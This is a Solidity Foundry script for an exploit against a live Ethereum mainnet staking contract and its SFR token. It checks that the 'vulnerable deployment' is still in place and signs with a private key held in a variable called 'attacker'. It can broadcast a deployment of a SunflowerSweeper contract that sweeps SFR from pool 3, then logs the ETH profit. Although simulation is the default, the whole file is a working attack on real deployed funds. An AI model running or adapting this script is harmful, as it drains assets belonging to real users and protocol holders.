// SPDX-License-Identifier: MIT
pragma solidity 0.8.30;

import "forge-std/Script.sol";
import {console2} from "forge-std/console2.sol";
import {SunflowerSweeper} from "../src/SunflowerSweeper.sol";

interface IERC20View {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
}
interface IV2View {
    function poolLength() external view returns (uint256);
    function poolInfo(uint256) external view returns (address, uint256, uint256, uint256, bool, uint256);
    function halfPeriod() external view returns (uint256);
    function getBlockRewardNow() external view returns (uint256);
}

/// @notice EX-294 guarded reproduction script (Ethereum mainnet chain id 1).
/// @dev Default mode is simulation (run without --broadcast). Live broadcast additionally requires
///      CONFIRM_BROADCAST=YES and a private RPC (see submit.sh / README.md).
///      Reads PRIVATE_KEY and RPC_URL only from env; never stores or prints the key.
contract Sweep294 is Script {
    address constant V2 = 0x8E678b655A6b6e7f31747557a6a90A529B67A990;
    address constant SFR = 0x8ab98C28295Ea3BD2DB6aC8b3CA57A625C054BD1;

    function run() external {
        require(block.chainid == 1, "WRONG CHAIN: expected Ethereum mainnet 1");
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address attacker = vm.addr(pk);
        uint256 sweepEth = vm.envOr("SWEEP_ETH", uint256(0.00025 ether));
        require(sweepEth > 0 && sweepEth <= 0.01 ether, "SWEEP_ETH out of guarded range");
        uint256 minEthBack = vm.envOr("MIN_ETH_BACK", sweepEth * 99 / 100);

        // Preflight: verify live vulnerable deployment before signing/broadcast
        require(V2.code.length > 0, "V2 has no code");
        require(IV2View(V2).poolLength() == 9, "unexpected poolLength");
        (address lp3, uint256 ap3, uint256 last3, uint256 acc3, bool lock3,) = IV2View(V2).poolInfo(3);
        require(lp3 == 0xed6b0dC3AA8dE5908aB857a70Cb2Ff657d9b6C5d, "pool3 lpToken changed");
        require(ap3 == 2000 && lock3, "pool3 parameters changed");
        require(IERC20View(SFR).totalSupply() >= IV2View(V2).halfPeriod(), "pool3 still locked");
        uint256 mcBal = IERC20View(SFR).balanceOf(V2);
        if (block.number > last3) {
            console2.log("blocks_since_last_update:", block.number - last3);
        }
        console2.log("chain_id:", block.chainid);
        console2.log("sender:", attacker);
        console2.log("V2_SFR_balance_before:", mcBal);
        console2.log("pool3_accSFRPerShare:", acc3);
        console2.log("blockRewardNow_wei:", IV2View(V2).getBlockRewardNow());
        console2.log("sweep_eth_wei:", sweepEth);
        console2.log("WARNING: live competition bot stream -> NO-GO; dry-run only unless explicitly acknowledged.");

        vm.startBroadcast(pk);
        SunflowerSweeper sweeper = new SunflowerSweeper();
        (uint256 sfrSwept, uint256 ethBack) = sweeper.run{value: sweepEth}(minEthBack);
        vm.stopBroadcast();

        console2.log("sweeper:", address(sweeper));
        console2.log("sfr_swept_wei:", sfrSwept);
        console2.log("eth_back_wei:", ethBack);
        console2.log("gross_eth_delta_before_gas:", int256(ethBack) - int256(sweepEth));
    }
}
